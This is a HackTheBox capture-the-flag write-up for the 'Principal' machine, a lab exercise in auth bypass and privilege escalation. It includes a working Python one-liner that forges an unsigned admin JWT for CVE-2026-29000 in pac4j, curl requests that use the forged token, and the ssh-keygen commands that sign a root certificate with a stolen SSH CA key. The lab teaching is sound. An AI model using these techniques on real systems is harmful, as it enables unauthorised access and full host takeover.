# **Principal - HackTheBox Writeup**

| **Detail** | **Info** |
| --- | --- |
| Machine | Principal |
| OS | Linux (Ubuntu) |
| Difficulty | Medium |
| Date Solved | 2 September 2026 |
| Link | [HTB-Principal](https://www.hackthebox.com/machines/principal) |

## Executive Summary
Principal is a medium rated Linux machine themed around a misplaced cryptographic trust, where the system verified the cryptographic envelope, but never validated the identity claim. The initial foothold for **user flag** exploits **CVE-2026-29000**, a pre-authentication bypass in **pac4jt**, where a PlainJWT wrapped inside a valid JWE envelope bypasses verification entirely. An admin token can be forged without needing any credential knowledge, which in turn grants access to plaintext SSH password for user ```svc-deploy```. For privilege escalation, a SSH certificate can be found in ```/opt/principal/ssh/```. The CA signs any certificate without validating user ```principal```'s claim, thus allowing bad actors to forge a certificate claiming to be root.

## Tools Used
- **nmap** - Network exploration and port scanning.
- **curl** - API interaction.
- **Python** - PlainJWT generation

## Reconnaissance
Full port scan with OS and service mapping:
```bash
nmap -sV -O -T4 10.129.37.190
```

Two ports can be seen from the scan.
```bash
PORT     STATE SERVICE    VERSION
22/tcp   open  ssh        OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 (Ubuntu Linux; protocol 2.0)
8080/tcp open  http-proxy Jetty
```

Mapped the target ip locally first, then opened the web with port 8080.

The website shows the login page for a corporate dashboard and management tools.
![Website Login Page](images/1.png)

## Enumeration
The website is powered by **pac4j v1.2.0**.

**pac4j** is an open-source security engine for Java that provides a unified framework for authentication and authorization.

A simple search shows that this version of **pac4j** is most likely to be vulnerable to **CVE-2026-29000**.

**CVE-2026-29000** affects JwtAuthenticator when processing encrypted JWEs, allowing bad actors to forge tokens and impersonate any user using only the server's public key. It comes from a logic error where the library fails to verify the cryptographic signature of an inner PlainJWT after decrypting a JWE envelope. Attackers can create a JWE-wrapped PlainJWT with arbitrary subject and role claims, which the vulnerable authenticator accepts as valid without signature verification.

Tried to find an entry point or potential attack surface.

### Javascript Source Code Analysis
Using Developer's console, the JavaScript logic for the login can be read, providing information about existing roles, api endpoints, and login process.
```javascript
const API_BASE = '';
const JWKS_ENDPOINT = '/api/auth/jwks';
const AUTH_ENDPOINT = '/api/auth/login';
const DASHBOARD_ENDPOINT = '/api/dashboard';
const USERS_ENDPOINT = '/api/users';
const SETTINGS_ENDPOINT = '/api/settings';

const ROLES = {
    ADMIN: 'ROLE_ADMIN',
    MANAGER: 'ROLE_MANAGER',
    USER: 'ROLE_USER'
};
```

These comments confirms that **CVE-2026-29000** is indeed possible.
```javascript
// Token is JWE encrypted - decryption handled server-side
// JWKS at /api/auth/jwks provides the encryption public key
```

### JWKS Enumeration
Fetch the server's public key from the JWKS endpoint.
```bash
curl http://principal.htb:8080/api/auth/jwks
```
```bash
{"keys":[{"kty":"RSA","e":"AQAB","kid":"enc-key-1","n":"lTh54vtBS1NAWrxAFU1NEZdrVxPeSMhHZ5NpZX-WtBsdWtJRaeeG61iNgYsFUXE9j2MAqmekpnyapD6A9dfSANhSgCF60uAZhnpIkFQVKEZday6ZIxoHpuP9zh2c3a7JrknrTbCPKzX39T6IK8pydccUvRl9zT4E_i6gtoVCUKixFVHnCvBpWJtmn4h3PCPCIOXtbZHAP3Nw7ncbXXNsrO3zmWXl-GQPuXu5-Uoi6mBQbmm0Z0SC07MCEZdFwoqQFC1E6OMN2G-KRwmuf661-uP9kPSXW8l4FutRpk6-LZW5C7gwihAiWyhZLQpjReRuhnUvLbG7I_m2PV0bWWy-Fw"}]} 
```

## Exploitation
Generate a custom PlainJWT based on the information learned from the JS file.
```python
python3 -c "
import base64, json, time
header = base64.urlsafe_b64encode(json.dumps({'alg':'none'}).encode()).rstrip(b'=')
payload = base64.urlsafe_b64encode(json.dumps({'sub':'admin','role':'ROLE_ADMIN','iss':'principal-platform','exp':9999999999}).encode()).rstrip(b'=')
print((header + b'.' + payload + b'.').decode())
"
```

Produced JWT:
```bash
TOKEN="eyJhbGciOiAibm9uZSJ9.eyJzdWIiOiAiYWRtaW4iLCAicm9sZSI6ICJST0xFX0FETUlOIiwgImlzcyI6ICJwcmluY2lwYWwtcGxhdGZvcm0iLCAiZXhwIjogOTk5OTk5OTk5OX0."
```

Sent a request using the fake token to pretend to be the admin and spoofed the machine.
```bash
curl http://principal.htb:8080/api/users -H "Authorization: Bearer $TOKEN"
```

Successful fake authorization reveals list of users only the admin should know:
```bash
{"users":[

{"lastLogin":"2025-12-28T09:15:00Z","active":true,"role":"ROLE_ADMIN","note":"","username":"admin","email":"s.chen@principal-corp.local","displayName":"Sarah Chen","department":"IT Security","id":1},

{"lastLogin":"2025-12-28T14:32:00Z","active":true,"role":"deployer","note":"Service account for automated deployments via SSH certificate auth.","username":"svc-deploy","email":"svc-deploy@principal-corp.local","displayName":"Deploy Service","department":"DevOps","id":2},

{"lastLogin":"2025-12-27T16:45:00Z","active":true,"role":"ROLE_USER","note":"Team lead - backend services","username":"jthompson","email":"j.thompson@principal-corp.local","displayName":"James Thompson","department":"Engineering","id":3},

{"lastLogin":"2025-12-28T08:20:00Z","active":true,"role":"ROLE_USER","note":"Frontend developer","username":"amorales","email":"a.morales@principal-corp.local","displayName":"Ana Morales","department":"Engineering","id":4},

{"lastLogin":"2025-12-26T11:30:00Z","active":true,"role":"ROLE_MANAGER","note":"Operations manager","username":"bwright","email":"b.wright@principal-corp.local","displayName":"Benjamin Wright","department":"Operations","id":5},

{"lastLogin":"2025-12-20T10:00:00Z","active":false,"role":"ROLE_ADMIN","note":"Security analyst - on leave until Jan 6","username":"kkumar","email":"k.kumar@principal-corp.local","displayName":"Kavitha Kumar","department":"IT Security","id":6},

{"lastLogin":"2025-12-28T13:10:00Z","active":true,"role":"ROLE_USER","note":"QA engineer","username":"mwilson","email":"m.wilson@principal-corp.local","displayName":"Marcus Wilson","department":"QA","id":7},

{"lastLogin":"2025-12-28T07:55:00Z","active":true,"role":"ROLE_MANAGER","note":"Engineering director","username":"lzhang","email":"l.zhang@principal-corp.local","displayName":"Lisa Zhang","department":"Engineering","id":8}],

"total":8}
```

The second acccount is interesting since they have the SSH certificate auth, where the **user flag** usually lives.

Sent another fake request as admin role, but towards a different api endpoint:
```bash
curl http://principal.htb:8080/api/settings -H "Authorization: Bearer $TOKEN"
```
```bash
{"integrations":[
    {"lastSync":"2025-12-28T12:00:00Z","status":"connected","name":"GitLab CI/CD"},
    {"lastSync":"2025-12-28T14:00:00Z","status":"connected","name":"Vault"},
    {"lastSync":"2025-12-28T14:30:00Z","status":"connected","name":"Prometheus"}
    ],

 "security":{
    "authFramework":"pac4j-jwt",
    "authFrameworkVersion":"6.0.3",
    "jwtAlgorithm":"RS256",
    "jweAlgorithm":"RSA-OAEP-256",
    "jweEncryption":"A128GCM",
    "encryptionKey":"D3pl0y_$$H_Now42!",
    "tokenExpiry":"3600s",
    "sessionManagement":"stateless"},
    
 "system":{
    "environment":"production",
    "serverType":"Jetty 12.x (Embedded)",
    "javaVersion":"21.0.10",
    "applicationName":"Principal Internal Platform",
    "version":"1.2.0"},

 "infrastructure":{
    "notes":"SSH certificate auth configured for automation - see /opt/principal/ssh/ for CA config.",
    "sshCaPath":"/opt/principal/ssh/",
    "sshCertAuth":"enabled",
    "database":"H2 (embedded)"}
}
```

With the complete credentials ```svc-deploy:D3pl0y_$$H_Now42!```, SSH is now accessible.

Retrieved the **user flag**.
![User Flag](images/3.png)

## Privilege Escalation
Navigate the directories to find anything that can create further privilege escalation.

Found SSH certificates for both private and public key in path ```/opt/principal/ssh```.
![Certificate](images/4.png)

These certificates can be utilized to bypass SSH login as ```root```.

### Forging Root Certificate
As ```svc-deploy```, generate a new SSH key pair to forge the root certificate:
```bash
ssh-keygen -t ed25519 -f /tmp/root_key
```

Sign the public key with the CA private key, setting principal to root.
```bash
ssh-keygen -s /opt/principal/ssh/ca -I "root-cert" -n "root" /tmp/root_key.pub
```

Copied the private key generated.
```bash
cat /tmp/root_key
cat /tmp/root_key-cert.pub
```

Back in my Kali machine, paste the copied private key.
```bash
nano /tmp/root_key
```

Then paste the copied certificate.
```bash
nano /tmp/root_key-cert.pub
```

Give permissions to the forged ```root_key```.
```bash
chmod 600 /tmp/root_key
```

SSH as root with the forged private key and certificate.
```bash
ssh -i /tmp/root_key -o CertificateFile=/tmp/root_key-cert.pub root@principal.htb
```

Retrieved **root flag**.
![Root Flag](images/5.png)

## Lessons Learned
1. Sensitive configuration or data like API endpoints shouldn't be embedded on the client side.
2. Do not store credentials as plaintext, especially in API responses.
3. SSH CA configurations must validate principal claims.
4. Always verify not only the cryptographic envelope, but also the identity inside.

## References
- [CVE-2026-29000](https://www.cve.org/CVERecord?id=CVE-2026-29000)
- [SSH Keygen Documentation](https://linux.die.net/man/1/ssh-keygen)